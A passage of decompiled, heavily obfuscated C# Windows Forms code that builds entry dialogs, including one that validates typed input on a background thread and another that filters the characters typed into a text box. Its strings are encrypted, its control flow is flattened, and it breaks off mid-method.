					CS_0024_003C_003E8__locals309._Pe = _1f(_003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(1564626071), CS_0024_003C_003E8__locals309._KF + CS_0024_003C_003E8__locals309._si - 180, num17, 180, 46, 0);
					num = -1357137332;
					continue;
				case 111u:
					num3 = 540;
					num = -765238266;
					continue;
				case 107u:
				{
					int num20;
					int num21;
					if (P_3.Length <= 0)
					{
						num20 = 1572779141;
						num21 = num20;
					}
					else
					{
						num20 = 1143453008;
						num21 = num20;
					}
					num = num20 ^ ((int)num2 * -22631823);
					continue;
				}
				case 17u:
					CS_0024_003C_003E8__locals309._3f.Controls.Add(CS_0024_003C_003E8__locals309._Pe);
					num = (int)(num2 * 671482094) ^ -143555105;
					continue;
				case 114u:
					CS_0024_003C_003E8__locals309._8j = 0;
					num = (int)((num2 * 2130432613) ^ 0x568486F3);
					continue;
				case 122u:
					CS_0024_003C_003E8__locals309._WH = [MethodImpl(MethodImplOptions.NoInlining)] (object obj3, EventArgs e) =>
					{
						_aG._b CS_0024_003C_003E8__locals313 = new _aG._b();
						CS_0024_003C_003E8__locals313._6B = CS_0024_003C_003E8__locals309;
						Thread thread = default;
						while (true)
						{
							int num27 = -769797913;
							while (true)
							{
								uint num28;
								switch ((num28 = (uint)(num27 ^ -1135680045)) % 6)
								{
								case 5u:
									break;
								case 4u:
								{
									int num31;
									int num32;
									if (CS_0024_003C_003E8__locals309._lc)
									{
										num31 = 888793321;
										num32 = num31;
									}
									else
									{
										num31 = 248405858;
										num32 = num31;
									}
									num27 = num31 ^ (int)(num28 * 1789368687);
									continue;
								}
								case 0u:
									return;
								case 1u:
									if (CS_0024_003C_003E8__locals313._nK.Length == 0)
									{
										num27 = (int)(num28 * 207584065) ^ -1599569666;
										continue;
									}
									while (true)
									{
										int num29;
										int num30;
										if (_dj._Pc(CS_0024_003C_003E8__locals313._nK))
										{
											num29 = -1271128916;
											num30 = num29;
										}
										else
										{
											num29 = -563546567;
											num30 = num29;
										}
										while (true)
										{
											switch ((num28 = (uint)(num29 ^ -1135680045)) % 9)
											{
											case 2u:
												num29 = -1032512406;
												continue;
											case 0u:
												return;
											case 5u:
												thread.IsBackground = true;
												num29 = (int)(num28 * 2032932873) ^ -485282270;
												continue;
											case 3u:
												CS_0024_003C_003E8__locals309._II(obj: true);
												num29 = -1915287257;
												continue;
											case 1u:
												break;
											case 7u:
												thread = new Thread([MethodImpl(MethodImplOptions.NoInlining)] () =>
												{
													_aG._b _qK = default;
													_aG _7k = default;
													string _mJ;
													bool _mL;
													while (true)
													{
														int num33 = -620055026;
														while (true)
														{
															uint num34;
															switch ((num34 = (uint)(num33 ^ -1285773751)) % 4)
															{
															case 0u:
																break;
															case 3u:
																_qK = CS_0024_003C_003E8__locals313;
																num33 = ((int)num34 * -1750314005) ^ -1692555335;
																continue;
															case 1u:
																_7k = CS_0024_003C_003E8__locals313._6B;
																num33 = (int)(num34 * 996151153) ^ -1187842202;
																continue;
															default:
																_mJ = null;
																_mL = false;
																try
																{
																	_mL = _dj._PL(CS_0024_003C_003E8__locals313._nK, out _mJ);
																}
																catch (Exception ex)
																{
																	while (true)
																	{
																		IL_0087:
																		int num35 = -205754117;
																		while (true)
																		{
																			switch ((num34 = (uint)(num35 ^ -1285773751)) % 3)
																			{
																			case 0u:
																				break;
																			case 2u:
																				goto IL_00a9;
																			default:
																				_mJ = _003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(-1846892530) + ex.Message;
																				goto end_IL_008c;
																			}
																			goto IL_0087;
																			IL_00a9:
																			_mL = false;
																			num35 = ((int)num34 * -178015524) ^ -1119365698;
																			continue;
																			end_IL_008c:
																			break;
																		}
																		break;
																	}
																}
																try
																{
																	CS_0024_003C_003E8__locals313._6B._3f.BeginInvoke((Action)(() =>
																	{
																		_7k._7J(_qK._nK, _mL, _mJ);
																	}));
																	return;
																}
																catch
																{
																	return;
																}
															}
															break;
														}
													}
												});
												num29 = ((int)num28 * -1992913408) ^ 0x46AB9649;
												continue;
											case 8u:
												CS_0024_003C_003E8__locals309._Oi(_003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(1361689393), _Di);
												num29 = -1245141931;
												continue;
											case 4u:
												CS_0024_003C_003E8__locals309._Oi(_003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(1630106202), _2G);
												num29 = -1738591945;
												continue;
											default:
												thread.Start();
												return;
											}
											break;
										}
									}
								case 3u:
									CS_0024_003C_003E8__locals313._nK = ((CS_0024_003C_003E8__locals309._QD.Text == null) ? "" : CS_0024_003C_003E8__locals309._QD.Text.Trim());
									num27 = -507221528;
									continue;
								default:
									CS_0024_003C_003E8__locals309._Oi(_003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-1290003017), _Di);
									try
									{
										CS_0024_003C_003E8__locals309._QD.Focus();
										return;
									}
									catch
									{
										return;
									}
								}
								break;
							}
						}
					};
					num = ((int)num2 * -1748092094) ^ 0x313707C4;
					continue;
				case 21u:
					num = (int)(num2 * 515297952) ^ -704047544;
					continue;
				case 80u:
					panel2.Controls.Add(label);
					label6 = _RK(_003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(1464621994), 18, 25, CS_0024_003C_003E8__locals309._si - 30, 16, _FC, ContentAlignment.MiddleLeft);
					label6.Font = new Font(_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-1508940790), 8.5f);
					num = -884125555;
					continue;
				case 24u:
					CS_0024_003C_003E8__locals309._Bk.Controls.Add(label5);
					CS_0024_003C_003E8__locals309._sl = _1f(_003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(1727256179), CS_0024_003C_003E8__locals309._si - 92, 20, 74, 34, 2);
					num = -1905433811;
					continue;
				case 25u:
				{
					CS_0024_003C_003E8__locals309._oB = [MethodImpl(MethodImplOptions.NoInlining)] (string text3, Color backColor2, Color foreColor) =>
					{
						CS_0024_003C_003E8__locals309._Sf.Text = ((text3 == null) ? "" : text3);
						int num29 = default;
						int num30 = default;
						bool flag = default;
						while (true)
						{
							int num27 = 614573967;
							while (true)
							{
								uint num28;
								int num32;
								int num31;
								switch ((num28 = (uint)(num27 ^ 0x1A1561D0)) % 11)
								{
								case 9u:
									break;
								case 10u:
									CS_0024_003C_003E8__locals309._Yj.Region = new Region(_Nd(new Rectangle(0, 0, num29, num30), num30 / 2));
									CS_0024_003C_003E8__locals309._Sf.Size = new Size(num29, num30);
									num27 = ((int)num28 * -1298972180) ^ 0x39096132;
									continue;
								case 8u:
									CS_0024_003C_003E8__locals309._Yj.Size = new Size(num29, num30);
									num27 = ((int)num28 * -1677667054) ^ -1635797958;
									continue;
								case 4u:
									if (!flag)
									{
										num27 = (int)(num28 * 1506263870) ^ -1060193624;
										continue;
									}
									num32 = 38;
									goto IL_013f;
								case 0u:
									num31 = 102;
									goto IL_00e3;
								case 5u:
									CS_0024_003C_003E8__locals309._Yj.Location = new Point(CS_0024_003C_003E8__locals309._si - num29 - 18, flag ? 5 : 9);
									num27 = 2029699858;
									continue;
								case 6u:
									CS_0024_003C_003E8__locals309._Sf.ForeColor = foreColor;
									num27 = ((int)num28 * -1133925551) ^ 0x15710D9D;
									continue;
								case 3u:
									num32 = 28;
									goto IL_013f;
								case 2u:
									flag = text3 == _003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(-764454756);
									if (!flag)
									{
										num27 = 1289706447;
										continue;
									}
									num31 = 132;
									goto IL_00e3;
								case 1u:
									CS_0024_003C_003E8__locals309._Yj.BackColor = backColor2;
									num27 = (int)(num28 * 1850741057) ^ -1424750673;
									continue;
								default:
									{
										CS_0024_003C_003E8__locals309._Sf.Font = new Font(_003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-1309552890), flag ? 13f : 9.5f, FontStyle.Bold);
										return;
									}
									IL_013f:
									num30 = num32;
									num27 = 369437051;
									continue;
									IL_00e3:
									num29 = num31;
									num27 = 763415112;
									continue;
								}
								break;
							}
						}
					};
					int num18;
					int num19;
					if (P_2 == null)
					{
						num18 = -179673781;
						num19 = num18;
					}
					else
					{
						num18 = -1677068352;
						num19 = num18;
					}
					num = num18 ^ ((int)num2 * -1540806538);
					continue;
				}
				case 11u:
					CS_0024_003C_003E8__locals309._bK.Visible = _dj._xh == 2;
					num = (int)((num2 * 321330083) ^ 0x3E775D11);
					continue;
				case 45u:
					CS_0024_003C_003E8__locals309._3f.KeyPreview = true;
					num = (int)(num2 * 2000401867) ^ -2101986387;
					continue;
				case 93u:
					CS_0024_003C_003E8__locals309._oB(_003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-1057927701), _4E, _FC);
					num = -364904927;
					continue;
				case 60u:
					num11 = num17 + 46 + 10;
					CS_0024_003C_003E8__locals309._bK = _1f(_003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(1727697364), CS_0024_003C_003E8__locals309._KF, num11, CS_0024_003C_003E8__locals309._si, 42, 1);
					num = -307884226;
					continue;
				case 102u:
					func2 = _4h;
					num = -1571082894;
					continue;
				case 46u:
				{
					Label value2 = _RK(_003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(1293597163), 122, 15, 190, 18, _XB, ContentAlignment.MiddleLeft);
					CS_0024_003C_003E8__locals309._Bk.Controls.Add(value2);
					if (CS_0024_003C_003E8__locals309._aF != null)
					{
						num = -629453587;
						continue;
					}
					text = "";
					goto IL_1854;
				}
				case 69u:
					CS_0024_003C_003E8__locals309._2d.Click += delegate
					{
						_li(CS_0024_003C_003E8__locals309._3f, CS_0024_003C_003E8__locals309._aF);
					};
					num = ((int)num2 * -2132514823) ^ 0x44B40D45;
					continue;
				case 53u:
					CS_0024_003C_003E8__locals309._KF = 30;
					num = ((int)num2 * -1879118386) ^ -810235752;
					continue;
				case 61u:
					CS_0024_003C_003E8__locals309._sl.Click += [MethodImpl(MethodImplOptions.NoInlining)] (object obj2, EventArgs e) =>
					{
						if (_LB(CS_0024_003C_003E8__locals309._aF))
						{
							while (true)
							{
								int num27 = -150450563;
								while (true)
								{
									uint num28;
									switch ((num28 = (uint)(num27 ^ -399691774)) % 4)
									{
									case 0u:
										break;
									case 3u:
										CS_0024_003C_003E8__locals309._sl.Text = _003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(111037902);
										CS_0024_003C_003E8__locals309._sl.ForeColor = _4H;
										num27 = -546984177;
										continue;
									case 1u:
										return;
									default:
										goto end_IL_000d;
									}
									break;
								}
								continue;
								end_IL_000d:
								break;
							}
						}
						CS_0024_003C_003E8__locals309._sl.Text = _003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(-361092965);
						CS_0024_003C_003E8__locals309._sl.ForeColor = _Di;
					};
					num = (int)((num2 * 1046367599) ^ 0x368DE9CE);
					continue;
				case 113u:
					CS_0024_003C_003E8__locals309._QD.BackColor = backColor;
					CS_0024_003C_003E8__locals309._QD.ForeColor = _7d;
					num = (int)(num2 * 686212423) ^ -386547622;
					continue;
				case 108u:
					CS_0024_003C_003E8__locals309._3f.Region = new Region(_Nd(new Rectangle(0, 0, CS_0024_003C_003E8__locals309._3f.Width, CS_0024_003C_003E8__locals309._3f.Height), 16));
					num = ((int)num2 * -1163802011) ^ -73673230;
					continue;
				case 74u:
					CS_0024_003C_003E8__locals309._Xg = func(170 + num9, 78);
					num = (int)(num2 * 1297971713) ^ -639868150;
					continue;
				case 68u:
					panel.BackColor = _oi;
					CS_0024_003C_003E8__locals309._3f.Controls.Add(panel);
					panel4 = new Panel();
					num = ((int)num2 * -1468316752) ^ -1068577004;
					continue;
				case 51u:
					label4 = _RK(_003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-1408945939), CS_0024_003C_003E8__locals309._KF + 12, 22, CS_0024_003C_003E8__locals309._si - 12, 28, _7d, ContentAlignment.MiddleLeft);
					label4.Font = font2;
					num = -1795929037;
					continue;
				case 26u:
					CS_0024_003C_003E8__locals309._lc = false;
					num = (int)((num2 * 794702178) ^ 0x20E68D3B);
					continue;
				case 109u:
					CS_0024_003C_003E8__locals309._3f.Controls.Add(label4);
					value = _RK(_003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(-224733081), CS_0024_003C_003E8__locals309._KF + 12, 54, CS_0024_003C_003E8__locals309._si - 12, 18, _FC, ContentAlignment.MiddleLeft);
					num = -1139511137;
					continue;
				case 50u:
					CS_0024_003C_003E8__locals309._oB(_003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(-1389209504), _Rd, _Di);
					num = -307884375;
					continue;
				case 23u:
					CS_0024_003C_003E8__locals309._si = num3 - CS_0024_003C_003E8__locals309._KF * 2;
					backColor = ColorTranslator.FromHtml(_003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(-195000287));
					font2 = new Font(_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-1508940790), 16.5f, FontStyle.Bold);
					num = -576694124;
					continue;
				case 96u:
				{
					int num14;
					int num15;
					if (!_PC._8B())
					{
						num14 = -2004862386;
						num15 = num14;
					}
					else
					{
						num14 = -1567779389;
						num15 = num14;
					}
					num = num14 ^ (int)(num2 * 1730593100);
					continue;
				}
				case 100u:
					panel2.Controls.Add(panel3);
					label = _RK(_003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(532361083), 18, 7, CS_0024_003C_003E8__locals309._si - 30, 18, _gg, ContentAlignment.MiddleLeft);
					label.Font = new Font(_003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(-226888411), 9.5f, FontStyle.Bold);
					num = -1421151390;
					continue;
				case 6u:
				{
					int num6;
					int num7;
					if (P_3 != null)
					{
						num6 = 742913602;
						num7 = num6;
					}
					else
					{
						num6 = 1747160261;
						num7 = num6;
					}
					num = num6 ^ ((int)num2 * -1250536157);
					continue;
				}
				case 115u:
					CS_0024_003C_003E8__locals309._3f.BackColor = _wF;
					num = ((int)num2 * -1603049994) ^ -470508961;
					continue;
				case 44u:
					CS_0024_003C_003E8__locals309._3f.Controls.Add(button);
					button.Click += delegate
					{
						_vH(CS_0024_003C_003E8__locals309._3f, CS_0024_003C_003E8__locals309._aF);
					};
					num = ((int)num2 * -387796652) ^ 0x4A6E1E26;
					continue;
				case 66u:
					text = CS_0024_003C_003E8__locals309._aF;
					goto IL_1854;
				case 36u:
					CS_0024_003C_003E8__locals309._rj.Click += delegate
					{
						try
						{
							CS_0024_003C_003E8__locals309._QD.Focus();
						}
						catch
						{
						}
					};
					num = ((int)num2 * -2040426162) ^ -737651124;
					continue;
				case 94u:
					CS_0024_003C_003E8__locals309._rj.Region = new Region(_Nd(new Rectangle(0, 0, CS_0024_003C_003E8__locals309._si - 36, 32), 8));
					num = ((int)num2 * -2045207478) ^ 0x29D187F3;
					continue;
				default:
					{
						CS_0024_003C_003E8__locals309._3f.Shown += delegate
						{
							try
							{
								CS_0024_003C_003E8__locals309._QD.Focus();
								while (true)
								{
									int num27 = 576369965;
									while (true)
									{
										uint num28;
										switch ((num28 = (uint)(num27 ^ 0x2D52C208)) % 4)
										{
										case 0u:
											break;
										default:
											return;
										case 1u:
										{
											int num29;
											int num30;
											if (CS_0024_003C_003E8__locals309._QD.Text.Length > 0)
											{
												num29 = -620035642;
												num30 = num29;
											}
											else
											{
												num29 = -1190923209;
												num30 = num29;
											}
											num27 = num29 ^ (int)(num28 * 156579484);
											continue;
										}
										case 2u:
											CS_0024_003C_003E8__locals309._QD.SelectAll();
											num27 = ((int)num28 * -366465050) ^ 0x264667F7;
											continue;
										case 3u:
											return;
										}
										break;
									}
								}
							}
							catch
							{
							}
						};
						try
						{
							CS_0024_003C_003E8__locals309._3f.ActiveControl = CS_0024_003C_003E8__locals309._QD;
						}
						catch
						{
						}
						if (CS_0024_003C_003E8__locals309._3f.ShowDialog(P_0) != DialogResult.OK)
						{
							goto IL_1929;
						}
						goto IL_1966;
					}
					IL_1966:
					if (CS_0024_003C_003E8__locals309._tC != null)
					{
						num4 = -864626537;
						num5 = num4;
					}
					else
					{
						num4 = -1231346498;
						num5 = num4;
					}
					goto IL_192e;
					IL_192e:
					switch ((num2 = (uint)(num4 ^ -615964110)) % 5)
					{
					case 4u:
						break;
					case 2u:
						return null;
					case 3u:
						goto IL_1966;
					case 1u:
						return CS_0024_003C_003E8__locals309._tC;
					default:
						return "";
					}
					goto IL_1929;
					IL_1929:
					num4 = -2135359300;
					goto IL_192e;
					IL_1854:
					label5 = _RK(text, 46, 40, CS_0024_003C_003E8__locals309._si - 160, 26, _7d, ContentAlignment.MiddleLeft);
					num = -437624440;
					continue;
				}
				break;
			}
		}
	}

	[MethodImpl(MethodImplOptions.NoInlining)]
	public static string _Dd(IWin32Window P_0, string P_1)
	{
		int num = 440;
		TextBox _Fk = default;
		Form _5b = default;
		Panel panel2 = default;
		Button button2 = default;
		int num7 = default;
		int num8 = default;
		Button button = default;
		int num6 = default;
		Font font2 = default;
		Font font3 = default;
		Panel panel = default;
		int num9 = default;
		Label label = default;
		Font font = default;
		string text = default;
		while (true)
		{
			int num2 = 109833187;
			while (true)
			{
				uint num3;
				string text2;
				int num10;
				switch ((num3 = (uint)(num2 ^ 0x23B0768D)) % 45)
				{
				case 14u:
					break;
				case 29u:
					_Fk.BackColor = _Ve;
					num2 = (int)(num3 * 36288242) ^ -1435656867;
					continue;
				case 33u:
					_5b.Controls.Add(panel2);
					num2 = (int)((num3 * 563973051) ^ 0x720472AF);
					continue;
				case 16u:
					button2 = _1f(_003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(39601015), num - num7 - 120, num8, 120, 40, 0);
					num2 = 1914231357;
					continue;
				case 34u:
					return null;
				case 35u:
					button.DialogResult = DialogResult.Cancel;
					_5b.Controls.Add(button);
					num2 = ((int)num3 * -1858114061) ^ -1965743415;
					continue;
				case 17u:
					_Fk.Size = new Size(num6 - 28, 20);
					num2 = (int)(num3 * 1443104567) ^ -303787726;
					continue;
				case 12u:
					_5b.AcceptButton = button2;
					_5b.CancelButton = button;
					_5b.KeyDown += (object obj, KeyEventArgs e) =>
					{
						if (e.KeyCode == Keys.Escape)
						{
							while (true)
							{
								int num11 = -689964790;
								while (true)
								{
									uint num12;
									switch ((num12 = (uint)(num11 ^ -1333494709)) % 3)
									{
									case 0u:
										break;
									default:
										return;
									case 1u:
										goto IL_002c;
									case 2u:
										return;
									}
									break;
									IL_002c:
									_5b.DialogResult = DialogResult.Cancel;
									_5b.Close();
									num11 = (int)((num12 * 861992868) ^ 0x3FEB4D87);
								}
							}
						}
					};
					num2 = (int)(num3 * 1885804478) ^ -1692994686;
					continue;
				case 4u:
					_5b.FormBorderStyle = FormBorderStyle.None;
					_5b.StartPosition = FormStartPosition.CenterParent;
					_5b.ShowInTaskbar = false;
					num2 = (int)((num3 * 859814846) ^ 0x7B099623);
					continue;
				case 3u:
					_5b.Shown += delegate
					{
						try
						{
							_Fk.Focus();
							_Fk.SelectAll();
						}
						catch
						{
						}
					};
					num2 = ((int)num3 * -979778442) ^ 0x6C6C26CF;
					continue;
				case 24u:
					panel2.Size = new Size(num, 5);
					panel2.BackColor = _oi;
					num2 = ((int)num3 * -2023885444) ^ 0x1E3E9F5C;
					continue;
				case 18u:
					num7 = 26;
					num2 = (int)(num3 * 1995339212) ^ -749389363;
					continue;
				case 37u:
					_Fk.Location = new Point(14, 10);
					num2 = (int)(num3 * 1367118859) ^ -241980574;
					continue;
				case 23u:
					_5b.Font = font2;
					_5b.Text = _003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(-811274663);
					_5b.Width = num;
					num2 = 1978645399;
					continue;
				case 8u:
					if (_Fk.Text != null)
					{
						num2 = 1150247990;
						continue;
					}
					text2 = "";
					goto IL_043a;
				case 41u:
					num6 = num - num7 * 2;
					num2 = ((int)num3 * -1066049461) ^ 0xF7D77FC;
					continue;
				case 10u:
					_5b.BackColor = _qD;
					num2 = ((int)num3 * -1252732384) ^ -1261559662;
					continue;
				case 1u:
					_Fk = new TextBox();
					num2 = ((int)num3 * -1814285515) ^ -1411146663;
					continue;
				case 15u:
					_5b = new Form();
					num2 = (int)((num3 * 448723598) ^ 0xF114C25);
					continue;
				case 36u:
					font3 = new Font(_003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-300841344), 13f, FontStyle.Bold);
					num2 = 636134878;
					continue;
				case 13u:
					panel.Size = new Size(num6, 40);
					panel.BackColor = _Ve;
					num2 = ((int)num3 * -1820688545) ^ -1031407114;
					continue;
				case 9u:
					panel2 = new Panel();
					panel2.Location = new Point(0, 0);
					num2 = ((int)num3 * -581222406) ^ 0x2E04A133;
					continue;
				case 11u:
					text2 = _Fk.Text.Trim();
					goto IL_043a;
				case 21u:
					_5b.Height = num8 + 40 + 22;
					_5b.Region = new Region(_Nd(new Rectangle(0, 0, _5b.Width, _5b.Height), 12));
					num2 = (int)((num3 * 763145268) ^ 0xC9C0627);
					continue;
				case 39u:
					panel.Location = new Point(num7, 84);
					num2 = ((int)num3 * -584829047) ^ 0x7D6BEA7D;
					continue;
				case 6u:
					panel = new Panel();
					num2 = ((int)num3 * -811154251) ^ -1531398912;
					continue;
				case 25u:
					_Fk.Font = font3;
					num2 = (int)((num3 * 1267235646) ^ 0x22400A92);
					continue;
				case 31u:
					_5b.Controls.Add(panel);
					num2 = (int)(num3 * 294932162) ^ -1426379750;
					continue;
				case 30u:
				{
					Label value2 = _RK(_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(858377936), num7, 54, num6, 18, _FC, ContentAlignment.MiddleLeft);
					_5b.Controls.Add(value2);
					num2 = 1374577904;
					continue;
				}
				case 0u:
					return null;
				case 7u:
					_Fk.BorderStyle = BorderStyle.None;
					num2 = (int)(num3 * 956343137) ^ -1322067333;
					continue;
				case 28u:
					num8 = num9 + 24;
					num2 = (int)((num3 * 1898604526) ^ 0x543F1B2D);
					continue;
				case 38u:
					label = _RK(_003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(149569943), num7, 22, num6, 28, _7d, ContentAlignment.MiddleLeft);
					label.Font = font;
					num2 = 2126436513;
					continue;
				case 22u:
					_5b.KeyPreview = true;
					num2 = ((int)num3 * -1894984042) ^ -570799421;
					continue;
				case 19u:
					panel.Region = new Region(_Nd(new Rectangle(0, 0, num6, 40), 8));
					num2 = ((int)num3 * -250134008) ^ 0xE7D4636;
					continue;
				case 42u:
					button2.DialogResult = DialogResult.OK;
					_5b.Controls.Add(button2);
					num2 = ((int)num3 * -976307431) ^ -2057266148;
					continue;
				case 40u:
					_5b.Controls.Add(label);
					num2 = (int)(num3 * 1481745669) ^ -57747867;
					continue;
				case 2u:
					font2 = new Font(_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-1508940790), 9.5f);
					num2 = 249799218;
					continue;
				case 43u:
				{
					panel.Controls.Add(_Fk);
					_Fk.TextChanged += delegate
					{
						int selectionStart = _Fk.SelectionStart;
						string text3 = _Fk.Text;
						StringBuilder stringBuilder = new StringBuilder();
						int num15 = default;
						char c = default;
						int num16 = default;
						string text4 = default;
						while (true)
						{
							int num11 = -2033692440;
							while (true)
							{
								uint num12;
								switch ((num12 = (uint)(num11 ^ -1216395493)) % 27)
								{
								case 9u:
									break;
								default:
									return;
								case 8u:
									_Fk.Text = stringBuilder.ToString();
									num15 = selectionStart + (_Fk.Text.Length - text3.Length);
									num11 = (int)(num12 * 681821329) ^ -1046381780;
									continue;
								case 11u:
									num15 = 0;
									num11 = (int)((num12 * 574484577) ^ 0x47C07B5B);
									continue;
								case 3u:
								{
									int num33;
									int num34;
									if (c <= '9')
									{
										num33 = -1591289265;
										num34 = num33;
									}
									else
									{
										num33 = -873741704;
										num34 = num33;
									}
									num11 = num33 ^ (int)(num12 * 486147154);
									continue;
								}
								case 24u:
								{
									int num28;
									if (stringBuilder.ToString() != _Fk.Text)
									{
										num11 = -1342188289;
										num28 = num11;
									}
									else
									{
										num11 = -1815349825;
										num28 = num11;
									}
									continue;
								}
								case 7u:
								{
									int num27;
									if (c == '1')
									{
										num11 = -1573925345;
										num27 = num11;
									}
									else
									{
										num11 = -2130085021;
										num27 = num11;
									}
									continue;
								}
								case 6u:
								{
									int num19;
